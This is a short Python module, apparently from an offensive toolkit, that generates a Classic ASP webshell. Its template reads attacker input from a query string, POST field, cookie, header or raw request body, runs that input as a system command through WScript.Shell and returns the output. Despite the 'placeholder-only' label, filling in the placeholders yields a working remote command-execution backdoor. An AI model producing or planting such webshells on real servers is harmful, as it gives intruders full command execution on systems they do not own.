"""Classic ASP skeleton builder (placeholder-only, pure)."""

from __future__ import annotations

from ..spec import WebshellSpec

_SAFE = set("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_")


def _param_name(spec: WebshellSpec) -> str:
    raw = (spec.param_name or "").strip()
    return raw if raw and set(raw) <= _SAFE else "__PARAM__"


def build_asp(spec: WebshellSpec) -> str:
    param = _param_name(spec)
    source = (spec.param_source or "GET").upper()
    if source == "POST":
        read = f'Request.Form("{param}")'
    elif source == "COOKIE":
        read = f'Request.Cookies("{param}")'
    elif source == "HEADER":
        read = f'Request.ServerVariables("HTTP_{param.upper()}")'
    elif source == "RAW_BODY":
        read = "Request.BinaryRead(Request.TotalBytes)"
    else:
        read = f'Request.QueryString("{param}")'
    return f"""<%
Dim __VAR__
__VAR__ = {read}
Set __SHELL__ = Server.CreateObject("WScript.Shell")
Set __PROC__ = __SHELL__.Exec(__VAR__)
Response.Write __PROC__.StdOut.ReadAll()
%>"""
